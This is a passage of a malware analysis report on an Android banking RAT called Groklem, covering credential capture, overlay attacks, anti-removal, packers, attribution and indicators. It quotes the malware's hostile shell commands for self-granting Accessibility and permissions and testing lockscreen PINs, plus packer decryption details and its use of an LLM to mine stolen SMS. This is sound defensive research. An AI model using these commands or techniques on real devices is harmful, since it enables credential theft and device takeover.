Because it is the one value constant across all six builds, it is worth being precise about what `58898125` is, and this lines up exactly with Telegram’s own “Bot API dialog IDs” spec. A bot API dialog ID runs from `-4000000000000` to `1099511627775`, and the type is encoded in the sign and magnitude: **users are the positive range `1` to `0xffffffffff` (`1099511627775`)**, basic groups are the real ID made negative (`-1` to `-999999999999`), and channels/supergroups carry the `-100` prefix. `58898125` is positive and far inside the user range, so by that spec it is a **user dialog ID**, not a group (those are negative) and not a channel (`-100…`). For a one-to-one chat the `chat_id` the bot posts to *is* that user’s own ID, so the beacon is messaging the operator’s personal account, not a broadcast channel. ([Telegram Bot API dialog IDs](https://core.telegram.org/api/bots/ids); range constants mirrored in [grammers-session](https://docs.rs/grammers-session/0.11.0/src/grammers_session/peer.rs.html).)

What that number does **not** give an outside analyst is the account behind it. Resolving a Telegram user by ID over MTProto requires that user’s `access_hash`, which a client only holds after it has already “encountered” the account through a shared group, a contact import, or a forwarded message; a cold ID cannot be resolved on its own ([Telethon: Users, Chats and Channels](https://docs.telethon.dev/en/stable/concepts/entities.html)). The reverse-lookup bots that claim to map an ID to a `@username` work only when the account was previously scraped from a public group, so a hit there is a lead to verify, not an identification. Likewise, a low numeric ID loosely suggests an older account, but Telegram publishes no such guarantee, so it is a weak signal only. The dependable path stays what it is above: the fixed `chat_id`, plus a recovered bot token, is what Telegram or law enforcement uses to tie the beacon to the person.

## Other capabilities

**WebView credential capture: it logs passwords and OTPs, and writes them to disk.** Class `z9q4n3k8x1m7.cr` injects JavaScript (`evaluateJavascript`) into WebViews, bridged to native through `addJavascriptInterface(..., "Android")` in `z9q4n3k8x1m7.zq`. The injected script `window.__androidCaptureCore` binds `input` / `change` / `blur` / `focus` / `submit` on every field (shadow DOM and dynamically added nodes included, via a `MutationObserver`) and reads each field’s live value. It classifies what it reads:

-   **Passwords and PINs:** a field is a password if `type == "password"` or its name/id/placeholder/autocomplete contains `pass`, `mpin`, or `pin`. The value goes to `capturePasswordInput`.
-   **OTPs and other sensitive fields:** the keyword list is `user`, `email`, `login`, `account`, `phone`, `mobile`, `number`, `tel`, **`otp`**, `passwd`, `credential`, `username`. The value goes to `captureSensitiveData`.
-   **Whole form submissions** go to `captureFormData`, and a custom-keypad handler (`[data-key]`) and a `returnResult` (“PIN/Result Captured”) path feed the same sinks. It also polls for login forms and formless inputs every 1.5 s and scrapes `localStorage` / `sessionStorage`.

Those native methods do not just forward the data, they persist it. `capturePasswordInput` / `captureSensitiveData` / `captureFormData` / `returnResult` each prepend a label and timestamp (`Password Input Captured`, `PIN/Result Captured`, `Form Data Captured`) and append the record to a `*_login_data.json` file under external storage (`FileOutputStream(g, true)`, append mode). So captured passwords, PINs and OTPs accumulate in a persistent on-device log, which the RAT’s file channel (folder service on tcp/5059, `send_k_ey_file*`) can then collect. This is a stored credential harvester, not a transient one.

### Local privilege escalation via the device’s own ADB

The command set has an `adb_pair` / `adb_search_pair` / `adb_set_pin` cluster, and it is not talking to the C2. It pairs with the phone’s *own* ADB daemon to climb from an ordinary app to the ADB `shell` user (uid 2000). The sample bundles the **Kadb** Kotlin ADB client and drives Android 11+ wireless debugging against localhost.

-   **Discovery.** It uses `NsdManager` to browse for the local pairing and connect services by their standard mDNS types, `_adb-tls-pairing._tcp` and `_adb-tls-connect._tcp`. It does not assume a fixed port: the discovery helper (`z9q4n3k8x1m7.ui1.f`) reads the host and port straight out of the resolved service record (`nsdServiceInfo.getHost()` / `getPort()`) and accepts the service only when the host is loopback (`127.0.0.1` or `::1`), discarding anything that resolves to a non-loopback interface. The port it connects to is whichever one the device’s own adbd advertises for wireless debugging, not a hardcoded `5555`.
-   **Pairing (SPAKE2).** It performs the ADB pairing handshake itself: the role labels `adb pair client` / `adb pair server`, and a key-derivation step labelled `adb pairing_auth aes-128-gcm key` feeding an HKDF that yields the AES-128-GCM session key.

![z9q4n3k8x1m7.fx0 in jadx: the ADB pairing-auth key derivation, HKDF (with the “HKDF may only be used for 255 \* HashLen bytes” guard) keyed with the label “adb pairing\_auth aes-128-gcm key”, producing the AES-128-GCM session key](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/3c501dc99b526f79.png)

It still needs the six-digit pairing code from the wireless-debugging notification; the status strings (`🔍 Searching pairing service...`, `❌ Pairing failed:`, `Adb Already Connected✅`, `First enter the pairing code from the notification!`) track that flow and report it back to the operator as `adbpair|||` / `adberror|||` messages.

Once paired, it opens a shell and runs commands with an authority an app can never hold on its own. The decompiled command strings spell out what it spends that power on:

-   `settings put secure enabled_accessibility_services <its own service>` and `settings put secure accessibility_enabled 1`: it **grants itself Accessibility**, silently, with no user tap. That one permission underwrites the keylogger, the overlays and full UI control.
-   `pm grant <pkg> <permission>`: grants itself dangerous permissions directly.
-   `locksettings verify --old "<pin>"`, `locksettings get-disabled`, `settings get secure lockscreen.password_type`, `dumpsys lock_settings | grep CredentialType:`: reads and tests the lockscreen credential, which pairs with the captured PIN and the `ran_som_war_scope` / `LOCK_advance:` lock commands.
-   `input keyevent KEYCODE_WAKEUP`, `wm size`: wakes and measures the screen for the HVNC session, behind the `black_on` / `adb_black_screen` overlays.

This is the same technique class documented in RedHook (Pradeo) and RatHat (Zimperium), and by this team in the YuanKong RAT: on-device wireless-ADB self-pairing for a local shell. Groklem is a separate family that reaches the same place with a different ADB library (Kadb, not libadb-android). The escalation is to shell uid 2000, not root.

### The install step is delegated, not performed here

The `Target_instal_Apk_with_Dropper_Job` command installs nothing inside Groklem. `z9q4n3k8x1m7.pb.j` builds a broadcast `Intent` with the custom action `asfasuidsfsudewbhdbhjfsdds`, sets its target package to `com.mentorship.national.govt` (`z9q4n3k8x1m7.pp0.X()`), attaches the extra `cmd=install_run`, and `sendBroadcast` s it. So `com.mentorship.national.govt` is a *separate* installer app that Groklem issues orders to over a broadcast IPC; it is not bundled in this sample, which is why there is nothing here to unpack for it. (The app the victim installs is Groklem itself, package `com.cdcp.wjqdfnw`.)

### App control, self-defense, and the overlay attack

The `apk_*` and `Attack_*` command clusters are not one feature; they are three. Traced to their handlers, they are install, removal, anti-removal, and the overlay attack.

**Install (`Target_instal_Apk_with_Dropper_Job`).** Handled in `z9q4n3k8x1m7.cc.L`, which calls `z9q4n3k8x1m7.pb.j`, the broadcast handoff to the `com.mentorship.national.govt` companion installer described above. Groklem never installs anything itself; it tells the companion to.

**Removal (`apk_remove`).** The handler launches the `z9q4n3k8x1m7.gb` coroutine, which sets the `uninstall_run` flag and drives the uninstall of the package in `z9q4n3k8x1m7.pp0.Z()` (`Uninstall_app`). Its default value is `com.cdcp.wjqdfnw`, Groklem’s own package, so out of the box this is a self-removal / clean-up command, but the target is a mutable field, so the operator can point it at another package (for example a competing app or a security tool).

**Anti-removal (`apk_protect_on` / `apk_protect_off`).** These flip a single `AtomicBoolean`, `appProtection`, in the accessibility engine (`PZjnhgSFxw.E0()` sets it true, `w0()` false). It defaults to false. While it is true, the accessibility event handler watches every screen the user opens and, when it recognises either the system uninstall confirmation (it matches the node text `"DELETE, Double tap and hold to DELETE."`) or the accessibility-service toggle in Settings (the switch ids `android:id/switch_widget` / `com.android.settings:id/switch_widget`), it immediately fires `performGlobalAction(GLOBAL_ACTION_BACK)` (and `HOME`) to bounce the user off the page. The impact is concrete: with protection on, a victim cannot reach the uninstall dialog for the app, and cannot turn off the accessibility permission that underwrites the keylogger, overlays and ADB escalation, because every attempt is slammed shut before they can tap confirm.

**The overlay attack (`Attack_run` / `Attack_off` / `Attack_chk` / `Attack_costom`).** Each first calls `z9q4n3k8x1m7.pk0.a(context)`, the `SYSTEM_ALERT_WINDOW` (draw-over-other-apps) permission check. `Attack_run` then calls `PZjnhgSFxw.D0()` (which launches the `z9q4n3k8x1m7.cw0` coroutine) to start the overlay-injection attack, and `Attack_off` calls `C0()` (the `aw0` coroutine) to stop it; `Attack_chk` just reports whether the overlay permission is held, and `Attack_costom` (a branch in `cc.y` that splits the command for arguments) sets a custom attack target. This is the delivery mechanism for the credential theft documented earlier: the operator-pushed overlays (`add_injet` / `edit_injet`) and the WebView injection (`cr` / `zq`) are drawn over the targeted app once `Attack_run` is active, so the victim types their banking password into Groklem’s window believing it is the real app.

## Related samples: one operator, six builds

Five related droppers unpack to the same payload family, and all six share one hard link: the **Telegram beacon `chat_id` `58898125`**, identical in every build. C2 IPs rotate, the packer differs, the lure changes, and the obfuscated class names are regenerated per build, but the operator’s own beacon chat is constant. That is the attribution anchor; everything else is per-build.

| Dropper SHA-256 | First seen | Packer | C2 (mainip) | Lure | Telegram chat_id |
| --- | --- | --- | --- | --- | --- |
| `0b0367d67d16658ad6dd850b3df3848f0e95c2d87bfa75f8a1ac9e55c7af2b5f` | 2026-11-05 | A (XOR) | 192.238.176.169 | eChallan (IN) | 58898125 |
| `a024c2e2746a4889532a7f68b498ba8758fd983c9a8501d9e9165acd652128c2` | 2026-11-03 | A (XOR) | 192.238.176.179 | eChallan (IN) | 58898125 |
| `ee6d5077cee6c1305819514322dc7860d11a83719eab0a38cc80831f6f59d11f` | 2026-10-31 | B (AES-GCM) | 154.198.53.150 | bzbzpaper (`scene=in…`) | 58898125 |
| `28bb7b89f5f88f81236d9849ce1984a4f445a6b6cd3bccf8579f443bb2e88b15` | 2026-10-28 | B (AES-GCM) | 45.192.214.73 | xvideos.com | 58898125 |
| `1747ac78c2cda775beb5d77fd7c1ca948560fc8bb3b20b24be86690343d9c46c` | 2026-09-25 | B (AES-GCM) | 203.91.75.232 | (none) | 58898125 |
| `4b6a11c4bb9ed8b772466d9f3e6c5cf454cc25965c0c8f776dad9e61171f095b` | 2026-09-25 | B (AES-GCM) | 192.229.87.171 | xvideos.com | 58898125 |

Payload dex SHA-256: 0b `0bf9340d048a941a709d2546a5883d50588e985cf2767fbf1d9aea75e354b655`, a024 `f49936e9fe3fe5038ae553f7df949553200364f535e470b185156f0647183fc7`, ee6d `d7a3c8773b82821389c6c391401ee46503aca437279c6db3d9410f629bf7f4f3`, 28bb `83de7bf4617ad10177ecc60241cba7a4f4fd52e9466b8194e55cedb623e0586e`, 1747 `ccf596a910e33f505a25e24e73d098633ac0a453318c9a49f28599555fb69b15`, 4b6a `54b16f929bada784c54bd43c5ef3b92fe4a0e86e4b6d467bc49390b8a76fc72b`.

Every payload carries `Main_Socket`, the `MianSocket` typo, `api.x.ai`, the `xAI_API` / `Get_AI_ANA_Data` commands, the “professional SMS analyzer” prompt, `target_dropper_pkgname = com.mentorship.national.govt`, and a public-IP geolocation lookup to `api.ipify.org`. The lures vary (India eChallan, adult-content bait, or none); the RAT does not. The two packer lines run concurrently (the oldest and newest builds use different loaders):

-   **Variant A (XOR):** loader stub with `p_dex` / `payload_%d.dex` / `STUB` / `M_ERR`, a 24-byte header, and a 3-op per-byte transform `((b ^ k1) - k2) ^ k3` (constants per build; 0b uses `0xD1 / 178 / 0x4E`, a024 `0x6F / 216 / 0x52`), then GZIP. The two November builds, whose C2s share `192.238.176.0/24`.
-   **Variant B (AES-GCM):** a stronger loader (`"invalid DEX count"`, `"protected payload initialization failed"`, `createDexLoader` in-memory class loading). Each payload is AES-256-GCM: a 40-byte header, a 12-byte nonce per blob, 128-bit tag, AAD = `BUILD_ID || int(1) || int(idx)`. The key is `recoverKey(hexA, hexB)` = `hex(A) XOR hex(B)` from two embedded 32-byte hex strings in `<clinit>`. The September-October builds.

So this is one actor iterating a builder: same RAT, same Grok pipeline, same beacon chat, with the packer, C2 and lure swapped between campaigns.

## Assessment

Groklem is an Android banking RAT with a conventional multi-channel raw-TCP backbone, an anti-analysis reflection-and-GZIP (or AES-GCM) packer, and a broad command set spanning overlay/web injection, keylogging, HVNC, a dropper, and lock-screen extortion. Its hardcoded targeting signals point to India and Bangladesh: the eChallan lure and the PhonePe hook toward India, and the Grok prompt’s `bKash` / `BDT` default toward Bangladesh. Because the actual bank and crypto identification is handed to Grok rather than a hardcoded list, the same build will also read a victim’s banking SMS from any other institution it finds, so those two markets are where the operator’s baked-in signals lean, not a hard boundary on where victims are. That LLM triage stage is what lifts it above the commodity baseline: with the operator’s own xAI key, it has Grok extract OTPs, transactions, balances and PIN resets from stolen SMS and estimate the victim’s balance, returning the result over the C2 socket.

The LLM dependency is also the operator’s exposure: an authenticated HTTPS call to a single commercial endpoint (`api.x.ai`), authenticated with a provider-issued key tied to an attacker-controlled account, both revocable and actionable by xAI. The whole campaign ties back to one constant, the shared Telegram beacon chat `58898125`, which survives every C2 rotation, packer change and lure swap across the six builds.

## Indicators

Split by durability. The **durable** set survives rebuilds and C2 rotation and is what to hunt on; the **per-build** set is this-campaign IOCs that will age out.

**Durable (family / operator level)**

-   Telegram beacon **`chat_id` `58898125`** (constant across all six builds; the strongest cross-build anchor).
-   Second-stage package name `com.mentorship.national.govt` (all six builds).
-   Grok usage: `POST https://api.x.ai/v1/chat/completions`, model `grok-4.20-0309-non-reasoning`, key set at runtime via C2 `xAI_API:<key>` (never embedded).
-   The Grok system prompts (verbatim, highly specific): `You are a professional SMS analyzer`, the rule `Currency must be auto-detected. Do NOT hardcode only BDT.`, and the output schema keys `pin_password_reset` / `salary_income` / `loan_emi` / `failed_transactions` / `account_creation` / `security_alerts`.
-   The misspelled command vocabulary: `AI_ANALICESS_DATA|||`, `Get_AI_ANA_Data`, `ai_is_done:true`, `SMS_Done`, `scren_redrport`, `Blcak_screen` / `adb_black_screen`, `AUTO_SYSTEAM`, `systeam_app`, `deleat_all_file`, `adbacesss_cmd_excute`, `phing_sh_capture_job_passwd`, `ran_som_war_scope`, `Target_instal_Apk_with_Dropper_Job`, `getLastDaysSms_for_AI`.
-   WebView inject internals: `window.__androidCaptureCore` and the `@JavascriptInterface` names `capturePasswordInput`, `captureSensitiveData`, `saveLoginData`, `saveSensitiveData`.
-   Hardcoded PhonePe accessibility hook (`event.getPackageName().equals("com.phonepe.app")`), five of six builds.
-   Packer-line signatures: Variant A `p_dex` + `payload_%d.dex` + `STUB` + `M_ERR`; Variant B `invalid DEX count` + `protected payload initialization failed` + `recoverKey` + `createDexLoader`.

**Per-build (rotate; see the campaign table)**

-   Six dropper SHA-256 and six payload-dex SHA-256 (tables above).
-   Six C2 IPs, each tcp/9999 command + separate feature sockets on 8888 / 5058 / 5055 / 5150 / 5000 / 5059. The two November builds share `192.238.176.0/24`.
-   Per-build packer asset name (`pPogPmRHrE`, `nJKKkZDIVc`, `EwYiogkemZlhQZpJnZVA`, `EptgsOjoOiHktObKPatx`, `yATrogBSTTcnnlS`, `NnpYynTHtfrG`) and the word-salad package / long-random `Application` class name.
-   Lure (per table): eChallan `echallan.parivahan.nic.in/challan`, `xvideos.com`, `bzbzpaper.com?scene=in878bz`, or none.
-   Signing: Android debug cert `a40da80a59d170caa950cf15c18c454d47a39b26989d8b640ecd745ba71bf5dc` (generic; not an anchor).
